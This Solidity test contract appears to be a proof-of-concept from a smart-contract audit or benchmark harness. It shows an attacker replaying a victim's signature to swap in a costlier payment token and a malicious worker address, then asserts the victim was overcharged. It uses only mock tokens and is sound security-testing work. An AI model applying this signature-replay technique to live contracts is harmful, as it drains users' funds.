// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L08_r1 is ExhibitHarness {
    MockERC20 public cheapToken;
    MockERC20 public expensiveToken;
    address public victim;
    address public attacker = makeAddr("attacker");

    function _setup() private {
        cheapToken = new MockERC20();
        expensiveToken = new MockERC20();
        blueprint.addPaymentAddress(address(cheapToken));
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(cheapToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000e18);

        victim = vm.addr(0xA11CE);
        cheapToken.mint(victim, 100e18);
        expensiveToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        cheapToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(cheapToken));
        _measureToken(address(expensiveToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
    }

    function exploit() internal override {
        _setup();

        // Victim signs intent: create agent paying with the cheap token
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        bytes32 pid = keccak256("victim project");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimCheapBefore = cheapToken.balanceOf(victim);
        uint256 victimExpBefore = expensiveToken.balanceOf(victim);

        // Attacker replays the signature from its own EOA, substituting the
        // expensive token and a malicious private worker address
        vm.startPrank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0xBAD), url, address(expensiveToken), sig
        );
        vm.stopPrank();

        // Victim was charged 1000e18 of the expensive token instead of 100e18 of cheap
        assertEq(
            expensiveToken.balanceOf(victim) + 1000e18,
            victimExpBefore,
            "victim not charged substituted token"
        );
        assertEq(cheapToken.balanceOf(victim), victimCheapBefore, "cheap token unexpectedly used");
        // Agent created with attacker-chosen worker, owned by victim's request
        assertEq(
            uint256(blueprint.requestDeploymentStatus(blueprint.getLatestDeploymentRequestID(victim)).status),
            uint256(2), // Status.Pickup => private worker forced
            "private worker not forced"
        );
    }
}
